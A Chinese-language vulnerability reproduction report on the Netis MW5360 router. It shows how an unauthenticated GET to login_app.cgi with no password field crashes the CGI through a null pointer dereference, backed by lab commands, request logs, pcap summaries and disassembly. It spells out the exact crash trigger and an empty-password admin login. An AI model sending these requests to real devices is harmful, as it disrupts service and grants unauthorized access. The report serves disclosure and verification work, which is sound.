# VULN-mw5360-39-nullderef-loginapp —— Netis MW5360 V1.0.1.7563 login_app.cgi 缺 password 字段即空指针解引用崩溃（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE），`IGD_CGI_FUN_MAP` 第 17 项 `login_app.cgi` → handler `login_app`（0x421a1c，flags=0x2，免登录）
- 类型：CWE-476 空指针解引用 —— `get_form_value(params, "password")` 在字段缺失时返回 `NULL`，
  handler 不做判空直接把它作为第一个参数交给 `strcmp()`（调用点 0x421a8c）
- 触发：未认证 GET `/cgi-bin/login_app.cgi`（不带 `password` 参数）
- 可观察现象（对照 → 触发）：
  - 对照 1：`POST login_app.cgi password=wrongpw` → HTTP 200 `["21"]`，boa.log 无崩溃行
  - 对照 2：`POST login_app.cgi password=`（空串，出厂管理员口令为空）→ HTTP 200 `["SUCCESS"]`，boa.log 无崩溃行
  - 触发：`GET /cgi-bin/login_app.cgi` → HTTP 200 **空 body**（CGI 子进程在写响应前已死），
    `/var/log/boa.log` 新增 `./login_app.cgi(segv_handler+0x40)[0x4071d0]`（segv 行 0 → 1）；
    `GET /login.html` 仍 200（boa 自身存活）
- 证据（本目录）：
  - `evidence/VULN-mw5360-39-nullderef-loginapp.pcap` —— 78 帧真实抓包，sha256
    `6f5c503f2025d35351305060660fc421f98ffaf471b142cf818023c7b9f62085`
  - `poc/vuln-mw5360-39-nullderef-loginapp.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证、单请求、稳定 SIGSEGV 打掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（只计稳定崩溃的 A:H；空指针解引用未体现可控写，不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，触发前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。`login_app.cgi` 在 `IGD_CGI_FUN_MAP` 里 flags=0x2（免登录位）。
- 不需要非默认配置：容器出厂 MIB 即可（管理员口令出厂为空，对照 2 用来证明 handler 正常路径可用）。
- 哪一层被卡住：`get_form_value`（0x407728）在参数链表里找不到字段时返回 `NULL`；`login_app`
  在 0x421a84 直接 `lw $a0, 0x18($fp)`（=NULL）后 `jal strcmp`（0x421a8c），MIPS 上读地址 0 →
  SIGSEGV → 二进制自带的 `segv_handler`（0x4071d0）写一行 `./login_app.cgi(segv_handler+0x40)[0x4071d0]`
  到 `/var/log/boa.log`，CGI 子进程退出，boa 继续服务。
- 与已交付条目的关系：`login_app.cgi`（handler `login_app` 0x421a1c）此前没有被任何已登记条目覆盖
  （VULN-08/12 在 `login.cgi` 的 handler `login` 0x421858；VULN-21 是 argv[0] 名过长；其余栈溢出
  都在 `skk_set.cgi` 的 setter 里）。本条是 `login_app` 自己的缺参路径：**空指针解引用**，不是
  缓冲区溢出、不依赖长输入。
- 未验证：真实设备、需要 password 字段之外的其它触发形状（例如 `password` 出现但值为 NULL 的
  编码变体）、RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现，tag `:1.0.1.7563`；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_noauth2_5 netis-mw5360:1.0.1.7563`（镜像名按 `docker images`
  自发现，tag `:1.0.1.7563`），`docker port mw5360_noauth2_5 80/tcp` 得宿主端口 56471
- 容器内观测（lab 特有）：`docker exec mw5360_noauth2_5 /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取崩溃行（qemu 的 stderr 也写在同一文件）。真实设备上对应的是进程/内核崩溃日志。
  PoC 通过 `docker ps` 按端口反查容器名，属于 lab 辅助步。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起全新容器（基线要求：boa.log 无 segv_handler 行）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_noauth2_5 "$IMG"
PORT=$(docker port mw5360_noauth2_5 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 手动跑 PoC
python3 poc/vuln-mw5360-39-nullderef-loginapp.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（另一个全新容器）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-39-nullderef-loginapp.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-39-nullderef-loginapp \
    --iface lo0 --capture-port $PORT2 --max-secs 60 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-39-nullderef-loginapp.pcap`，78 帧，sha256
  `6f5c503f2025d35351305060660fc421f98ffaf471b142cf818023c7b9f62085`
- 本次运行 nonce：`RV-c7422c4b1c114d30ea117237`（5 个请求都带 `X-Repro-Nonce` 头，
  PCAP 原始字节里可检索到 5 次，repro-verify 已校验）
- 逐流摘要（`tshark -d tcp.port==56471,http -Y http`，帧号 / 相对时间）：
  - frame 5 t=0.00: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 23 t=0.24: 200（`login_flag`:`0`，未登录）
  - frame 32 t=0.26: `POST /cgi-bin/login_app.cgi`（对照 1，Content-Length 16：`password=wrongpw`）
    → frame 37 t=0.34: 200，body `["21"]`
  - frame 46 t=0.53: `POST /cgi-bin/login_app.cgi`（对照 2，Content-Length 9：`password=`）
    → frame 51 t=0.62: 200，body `["SUCCESS"]`
  - frame 59 t=0.81: `GET /cgi-bin/login_app.cgi`（触发，无 `password` 字段）
    → frame 62 t=0.95: 200，body **为空**
  - frame 71 t=1.16: `GET /login.html` → frame 73: 200（5107 字节，boa 仍活着）
  - 全部从 127.0.0.1 临时端口发往 127.0.0.1:56471

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_lines=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie): HTTP 200 login_flag=0
[PASS] control: POST password=wrongpw -> ["21"], no segv: HTTP 200 body='["21"]' segv_lines=0
[PASS] control: POST password= (empty) -> ["SUCCESS"], no segv: HTTP 200 body='["SUCCESS"]' segv_lines=0
trigger GET /cgi-bin/login_app.cgi -> HTTP 200 body='' new_segv=['./login_app.cgi(segv_handler+0x40)[0x4071d0]']
[PASS] trigger: GET login_app.cgi (no password field) returns HTTP 200 empty body: HTTP 200 body=''
[PASS] trigger: boa.log gains one ./login_app.cgi(segv_handler+0x40)[0x4071d0] line: segv_lines 0->1
[PASS] after: /login.html still answers 200 (boa alive): HTTP 200
```

### 5.3 静态依据（netis.cgi.mips）

- `IGD_CGI_FUN_MAP` 0x43a8c0 中 `login_app.cgi` → 0x421a1c，flags=2（免登录）。
- `login_app`（0x421a1c）：
  - 0x421a54–0x421a68：`get_form_value(params, "password")`（串 "password" 在 0x42932c）结果存 `$fp+0x18`；
  - 0x421a6c–0x421a78：`apmib_get(0x15e, $fp+0x1c)`，把存储的管理员口令读到栈上缓冲；
  - 0x421a84–0x421a8c：`lw $a0, 0x18($fp)`（无判空）、`move $a1, $fp+0x1c`、`jal strcmp`；
  - 0x421a98 起：`strcmp` 返回 0 → `printf("[\"SUCCESS\"]")`；非 0 → 走 0x15e 之外再比
    `apmib_get(0x118)` 一次，最后 `printf("[\"%d\"]", 0x15)` 即 `["21"]`。
- `get_form_value`（0x407728）字段缺失返回 0（NULL）——同一套判断在其它 handler 里都有显式
  `bnez` 判空（例如 `lte_sendDraftMsg` 0x41dee0、`lte_delmsg` 0x41d8c0），唯独 `login_app` 漏了。
- `segv_handler` 的落盘格式 `./<argv0>(segv_handler+0x40)[0x4071d0]` 直接出现在 boa.log。

### 5.4 MANIFEST 登记

`repro-verify.sh ... --update-manifest` 写入：verdict=PASS、pcap 帧数 78、pcap_sha256
`6f5c503f2025d35351305060660fc421f98ffaf471b142cf818023c7b9f62085`、
nonce `RV-c7422c4b1c114d30ea117237`、verified_at 由脚本生成。

## 6. 对照表

| # | 请求 | 参数 | HTTP | body | boa.log segv 行 |
|---|---|---|---|---|---|
| 1 | GET skk_get.cgi?app=routerState | 无 Cookie | 200 | login_flag=0 | 0 |
| 2 | POST login_app.cgi | `password=wrongpw` | 200 | `["21"]` | 0 |
| 3 | POST login_app.cgi | `password=` | 200 | `["SUCCESS"]` | 0 |
| 4 | GET login_app.cgi | 无 `password` 字段 | 200 | 空 | **+1** `./login_app.cgi(segv_handler+0x40)[0x4071d0]` |
| 5 | GET login.html | — | 200 | 5107 字节 | 不变（boa 存活） |

## 7. 没测的部分

- 没在真实设备上验证；`/var/log/boa.log` 的观测依赖 lab 镜像的 `docker exec`。
- 没有尝试把空指针解引用转成可控写/代码执行：`strcmp(NULL, stored)` 的读地址固定为 0，
  不提供可控内存访问，不声称 RCE。
- 没有测试比“字段完全缺失”更宽的编码变体（例如 `password` 反复出现、超长键名等）。
- 没有枚举同一个空指针路径在别的 handler 里是否也存在（本轮只测 `login_app`）。
